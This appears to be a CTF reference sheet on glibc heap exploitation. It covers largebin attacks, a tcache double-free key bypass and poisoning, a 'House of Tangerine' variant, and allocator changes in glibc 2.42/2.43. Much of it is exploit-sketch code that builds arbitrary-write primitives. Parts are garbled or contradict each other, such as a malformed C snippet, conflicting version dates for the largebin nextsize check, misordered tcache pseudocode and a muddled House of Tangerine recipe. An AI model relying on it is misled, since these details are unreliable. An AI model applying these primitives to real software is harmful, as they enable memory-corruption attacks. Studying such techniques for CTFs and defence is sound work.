# CTF Pwn - Heap: Largebin Attack and tcache on glibc 2.35+

## Largebin Attack — Dedicated Technique (TravelGraph / Setjmp 2024)

**When to use:** glibc 2.30+ with heap overflow / UAF that can corrupt a largebin chunk's `bk`, `bk_nextsize`, or `fd_nextsize`. Variants abused in *TravelGraph (2024)* and *Setjmp (2024)* where tcache was full/isolated and only unsorted/largebin path was reachable.

**Background — largebin structure:**
```c
// glibc malloc/malloc.c — malloc_chunk for large sizes (0x400+)
struct malloc_chunk {
    size_t      prev_size;
    size_t      size;             // | PREV_INUSE | IS_MMAPPED | NON_MAIN_ARENA
    struct malloc_chunk *fd;      // largebin doubly-linked list (insertion order)
    struct malloc_chunk *bk;
    struct malloc_chunk *fd_nextsize; // sorted by size (descending)
    struct malloc_chunk *bk_nextsize;
};
// Each largebin index holds chunks of a size range, sorted largest→smallest via fd_nextsize.
```

**Safe-unlink checks for largebins (glibc ≥ 2.30):**
```c
// _int_free / unlink_chunk validation — large chunks must pass both:
if (chunksize(P) != prev_size(next_chunk(P))) abort();
if (FD->bk != P || BK->fd != P) abort();                          // fd/bk check
if (FD_nextsize->bk_nextsize != P || BK_nextsize->fd_nextsize != P) abort(); // nextsize check
```

**bk_nextsize attack primitive:**

During insertion of a new large chunk `victim` into a largebin where `victim->size` is not the largest:

```c
// malloc.c — insertion into largebin (simplified):
if ((unsigned long)(size) < (unsigned long)chunksize_nomask(bck->bk_nextsize->...))) {
    fwd = bck;
    bck = bck->bk_nextsize;
    fwd->bk_nextsize = bck->bk_nextsize; // arbitrary write if bck->bk_nextsize corrupted
}
```

If attacker corrupts a freed largebin chunk's `bk_nextsize` to `target - 0x20`, the assignment `fwd->bk_nextsize = victim` writes `victim` (heap address) to `*(target)`. With a second insertion, attacker can also corrupt `bk` to write `main_arena` address to `target`.

**Classic Largebin Attack Steps (with safe-unlink bypass):**

```python
from pwn import *

# 1. Allocate 2 large chunks (>0x400) that land in same largebin range
#    and a guard chunk to prevent consolidation.
a = malloc(0x428)  # A  -> will be freed to unsorted → largebin
b = malloc(0x428)  # B  -> second largebin chunk (size differs by 0x10 to trigger branch)
guard = malloc(0x28)

# 2. Free A to unsorted, then trigger sort into largebin via large allocation
free(a)
malloc(0x500)  # forces unsorted → largebin sorting; A now in largebin

# 3. Forge fake chunk that passes safe-unlink inside A (self-pointing)
#    Required for any later unlink/consolidation — otherwise free(B) aborts.
fake = flat({
    0x00: p64(0),
    0x08: p64(0x430 | 1),
    0x10: p64(a_addr),       # fd -> self
    0x18: p64(a_addr),       # bk -> self
    0x20: p64(a_addr),       # fd_nextsize -> self
    0x28: p64(a_addr),       # bk_nextsize -> self
})
edit(a, fake)  # overflow/UAF writes fake metadata into freed A

# 4. Corrupt B's bk_nextsize while B is still allocated or freed but not yet sorted
#    Goal: next largebin insertion writes heap addr to target (e.g., __free_hook, global array)
target = free_hook - 0x20  # bk_nextsize write is at offset 0x28 → target-0x20
edit(b, p64(0)*3 + p64(target))  # overwrite bk_nextsize field at +0x28

# 5. Free B → unsorted → next malloc sorts both A and B into largebin
#    Insertion path follows corrupted bk_nextsize → writes heap addr to target
free(b)
malloc(0x500)  # triggers largebin insertion → arbitrary heap write to target

# 6. Follow-up: overwrite target with system / stack pivot
#    Second variant: corrupt bk (fd/bk path) to write libc main_arena to target+8
```

**Key requirements:**
- Need at least 2 large chunks in same bin index but different sizes (so `size < bck->bk_nextsize->size` branch is taken).
- Need overflow/UAF to overwrite `fd/bk/fd_nextsize/bk_nextsize` before sorting.
- Safe-unlink bypass: all four pointers of the fake chunk point to itself (self-referential). Real exploit does not need to pass unlink unless consolidation is triggered — pure largebin insertion only needs the `bk_nextsize` corruption, but any `free()` that consolidates must pass the full check.
- glibc 2.32+ adds `safe-linking` for tcache but not for largebin `bk_nextsize` — the largebin nextsize pointers remain raw, making the primitive still viable in 2024 challenges.

**TravelGraph / Setjmp (2024) takeaways:**
- Both challenges isolated tcache (counts exhausted or `calloc` path) and forced unsorted/largebin path.
- TravelGraph used a `Graph` object with `size` field adjacent to heap chunk metadata — overflow `size` to make chunk appear large, then largebin insertion overwrote a function pointer table.
- Setjmp used `jmp_buf` as target: overwriting `__jmpbuf[6]` (saved RSP) via largebin `bk_nextsize` write gave RIP control on next `longjmp`.

**Mitigations & detection:**
- glibc 2.38 tightened `largebin` insertion: early abort if `bk_nextsize->fd_nextsize != bck`. Bypass requires the fake `bk_nextsize` chain to be a valid circular list (self-pointing satisfies).
- Always check tcache counts first — if tcache bin is not full (count < 7 on 2.39), `free()` goes to tcache, not unsorted/largebin. Drain tcache or use `calloc`-sized allocations to bypass (see tcache 2.39 note).

## tcache 2.39 Changes — Key, Count, and calloc

**glibc 2.39 tcache layout (x86-64):**

```c
typedef struct tcache_entry {
    struct tcache_entry *next;  // +0x00: safe-linked (mangled)
    uintptr_t            key;   // +0x08: random tcache key (double-free detection)
} tcache_entry;

typedef struct tcache_perthread_struct {
    uint16_t      counts[TCACHE_MAX_BINS];  // +0x00: per-bin counts, 64 x 2 bytes = 0x80 bytes
    tcache_entry *entries[TCACHE_MAX_BINS]; // +0x80: heads (mangled next)
} tcache_perthread_struct;
// On 2.39, TCACHE_MAX_BINS=64, max count per bin = 7 (7 since 2.29, unchanged in 2.39)
```

**What 2.39 actually does (malloc/malloc.c, tag glibc-2.39):**
- `key` at `+0x08` dates to 2.32, not 2.39. Double-free detection compares `e->key == tcache_key` in `_int_free` (malloc.c:4527) and walks the bin list to confirm before aborting. `tcache_key` is a process-wide `static uintptr_t` (malloc.c:3127-3128), seeded once from getrandom in `tcache_key_initialize` (malloc.c:3140-3152) — it is NOT per-thread and does NOT live in `tcache_perthread_struct`, so every thread shares the same key value.
- `counts[]` is `uint16_t counts[TCACHE_MAX_BINS]` (malloc.c:3120): 64 entries x 2 bytes = 128 bytes, so `entries[]` starts at +0x80, not +0x40. Max count enforced as 7 — freeing an 8th chunk of the same size goes to fastbin/unsorted, not tcache. **Count = 7 is the hard limit on glibc 2.39 Ubuntu 24.04.**
- **`calloc` bypasses tcache on 2.39:** `__libc_calloc` calls `_int_malloc` directly (malloc.c:3754) and never runs the tcache fast path, which lives only in `__libc_malloc` (malloc.c:3304-3327). `calloc` drawing from tcache is a glibc 2.41 change: `tcache_try_malloc` (defined malloc.c:3349, called from `__libc_calloc` at malloc.c:3795). On 2.39, `calloc` neither pops tcache chunks nor runs the key check.

```python
# tcache 2.39: key at +0x08 (process-wide), counts uint16_t, entries at +0x80, count 7, calloc bypasses tcache

# Double-free detection (tcache_put):
#   e->key = tcache_key;
#   if (counts[bin] >= 7) goto fastbin;
#   if (e->key == tcache_key) abort("double free or corruption (out)");

# tcache_get (malloc):
#   e = entries[bin];
#   entries[bin] = REVEAL_PTR(e->next);
#   --counts[bin];

# Safe-linked next: next = PROTECT_PTR(chunk_addr, target)
#   PROTECT_PTR(pos, ptr) = ptr ^ (pos >> 12)
```

**Double-free key detection bypass pattern:**

```python
from pwn import *

# Scenario: UAF gives double-free on same chunk without intermediate malloc.
# On 2.39, second free aborts if e->key already == tcache_key.

# 1. Allocate and free once (key written, count=1)
p = malloc(0x40)
free(p)  # chunk->key = tcache_key

# 2. Reallocate (malloc pops from tcache, key field becomes user data)
q = malloc(0x40)  # same chunk, now allocated; key field is writable payload area
# Overwrite key field at +0x08 to break detection
payload = p64(0) + p64(0)  # +0x00 next, +0x08 key = 0 (not equal to tcache_key)
edit(q, payload)

# 3. Free again — now e->key != tcache_key, so second free succeeds (no abort)
free(q)  # bypassed!

# 4. calloc is tcache-neutral on 2.39, tcache-aware on 2.41+:
#    On 2.39 calloc never pops tcache, so it cannot clear a stale key and a
#    double-free still aborts on the key check — use calloc as grooming that
#    leaves counts[] and keys untouched:
free(p)  # after bypass, chunk is in tcache again with fresh key
r = calloc(1, 0x40)  # 2.39: fresh chunk via _int_malloc, tcache state unchanged
#    On 2.41+ calloc pops from tcache and zero-fills: if it reuses a chunk you
#    still hold a dangling pointer to, the in-memory key field is cleared to 0,
#    so a stale free passes the e->key != tcache_key fast check.

# 5. Classic tcache poisoning after bypass:
#    Free -> edit fd (mangled) -> malloc -> malloc returns target
free(p)
edit(p, p64((target ^ (p_addr >> 12))))  # mangle fd at +0x00
malloc(0x40)  # pop p
malloc(0x40)  # returns target → arbitrary write
```

**Key takeaways for CTF (2024+):**
- Always consider `key at +0x08` when crafting fake tcache chunks — zero it or set to non-key value before second free.
- Count 7: after 7 frees of same size, the 8th free leaks to unsorted/fastbin — useful to force largebin path (see Largebin Attack).
- `calloc` bypasses tcache on 2.39 (through 2.40): challenge allocations via `calloc` never touch tcache state, which makes calloc handy for grooming without disturbing counts/keys. Starting with 2.41, `calloc` shares the tcache path (`tcache_try_malloc`), so tcache poisoning works through `calloc` too — but you must account for the implicit `memset(0)` clobbering the next/key fields.

## House of Tangerine — tcache Count + Unsorted Bin Variant

**When to use:** glibc 2.39 (Ubuntu 24.04) where tcache count is 7 and `calloc` bypasses tcache (`__libc_calloc` goes straight to `_int_malloc`). House of Tangerine bridges tcache and unsorted bin to get arbitrary write without a direct overflow into `fd`.

**Vulnerability requirements:** UAF or off-by-one that can corrupt the `counts[]` byte or leak heap, plus ability to allocate large chunks.

**Core idea:**
1. Fill tcache bin (count 7) for size `0x40` so next `free(0x40)` goes to unsorted bin instead of tcache.
2. Use UAF to corrupt the tcache count byte for another size (or the same size) to `0xff`, allowing an extra `malloc` to underflow the count and later write out-of-bounds via tcache stash.
3. Free a large chunk (>0x400) that lands in unsorted bin, then allocate to trigger largebin sorting that writes `main_arena` to a tcache `next` pointer.

**Minimal exploit sketch:**

```python
# 1. Fill tcache 0x40 count to 7
chunks = [malloc(0x40) for _ in range(8)]
for c in chunks[:7]:
    free(c)                      # tcache count = 7 (full)
free(chunks[7])                  # 8th free → unsorted bin (not tcache)
# chunks[7] now in unsorted with fd/bk = main_arena+...

# 2. Corrupt tcache count for 0x40 to 0xff via UAF on tcache_perthread_struct
#    tcache_perthread_struct is allocated at heap base via first malloc
#    Overflow from adjacent chunk into counts[bin_index] byte
edit(overflow_chunk, p16(0xffff))  # set count byte to large value

# 3. Drain tcache to trigger stashing unlink (see tcache Stashing Unlink Attack)
#    Now malloc from largebin will stash remaining chunks into tcache,
#    and corrupted count allows writing main_arena pointer to arbitrary target
for _ in range(7):
    malloc(0x40)

# 4. Corrupt unsorted chunk's bk to target-0x10
edit(unsorted_chunk, bk=target-0x10)
malloc(0x40)  # stashes bk → target gets linked into tcache → next malloc returns target
malloc(0x40)
pwn = malloc(0x40)  # == target → arbitrary write (e.g., __free_hook / _IO_list_all)
```

**Why 2.39 matters:** On 2.39, `calloc` bypasses tcache, so House of Tangerine's `count` corruption can be stabilized with `calloc` allocations that don't affect counts. On 2.41+, `calloc` shares the tcache path and decrements the same `counts[]` entry, so the attacker must account for it or use `count 7` saturation to force the unsorted bin path explicitly.

**References:** House of Tangerine — 2024 CTF, glibc 2.39 adaptation of House of Muney / tcache stash.

## glibc 2.42 / 2.43 Allocator Changes (Ubuntu 26.04 ships 2.43)

Check the libc version first. Recipes written for 2.39 (previous section) break at 2.42 and again at 2.43.

| Allocator state | 2.39 | 2.42 | 2.43 |
|-----------------|------|------|------|
| fastbins, `malloc_consolidate` | present | present | **removed** (`mallopt(M_MXFAST)` is a no-op) |
| default tcache depth per bin (`TCACHE_FILL_COUNT`) | 7 | 7 | **16** |
| tcache bins (`TCACHE_MAX_BINS`) | 64 | 76 = 64 small + 12 large | 76 |
| per-bin `uint16_t` array | `counts[]` (chunks in bin) | `num_slots[]` (free slots left) | `num_slots[]` |
| `entries[]` offset in `tcache_perthread_struct` | `+0x80` | `+0x98` (76 x 2 bytes; confirm in gdb) | `+0x98` |
| double-free scan when `e->key == tcache_key` | the chunk's own bin | all 76 bins | all 76 bins |
| small chunk leaving the normal free path | unsorted bin first | straight to its small bin (since 2.41) | straight to its small bin |
| largebin insertion | no `nextsize` check | `nextsize` integrity check added | same |
| large tcache (chunks above `0x410`) | none | 12 bins, used only if `glibc.malloc.tcache_max` is raised (max 4194304); a bin holds several sizes sorted ascending | same, but retrieval needs the exact chunk size; mmapped chunks may enter tcache |
| tcache metadata initialisation | at first malloc | at first malloc | lazy; the first eligible free can create it |
| mmapped chunk total size | `prev_size + chunksize` | same | `prev_size + chunksize + CHUNK_HDR_SZ` (`0x10` on x86-64) |

Consequences:

- **2.43:** every fastbin technique is gone (fastbin dup, `fd` corruption, reverse-into-tcache, `global_max_fast`). With tcache full, a small free is consolidated with its neighbours immediately. Seven frees of one size no longer fill a tcache bin; it takes 16.
- **2.42+:** how2heap `large_bin_attack` and `fastbin_reverse_into_tcache` abort as written. Changing a freed chunk's size field no longer hides it from the double-free scan.
- **2.42+:** "tcache relative write" is dead. On 2.30 to 2.41, overwriting `mp_.tcache_bins` with a large value (a largebin attack is enough) lets an oversized request compute a `tc_idx` past `tcache_perthread_struct`, so a count and a chunk pointer are written at a chosen heap offset. 2.42 compares the index against the constant `TCACHE_SMALL_BINS`.
- **2.42 only:** a fastbin loop still yields a duplicate. With tcache empty and 8 chunks in a fastbin, point the last chunk's `fd` at the second chunk; the next `malloc` moves 7 entries into tcache and leaves that chunk in both lists, so after draining six entries two `malloc` calls return the same pointer.

**Key insight:** On 2.42+ forge `num_slots` as "room left" (0 disables a bin) and place `entries` at `+0x98`. On 2.43 plan around tcache, small bins and unsorted/large bins only, with depth 16.

**Sources:** https://www.andsopwn.com/blog/glibc243/, https://www.converter258.cn/research/glibc-large-tcache/, https://d4r30.github.io/heap-exploit/2025/11/25/tcache-relative-write.html, https://github.com/shellphish/how2heap/issues/204
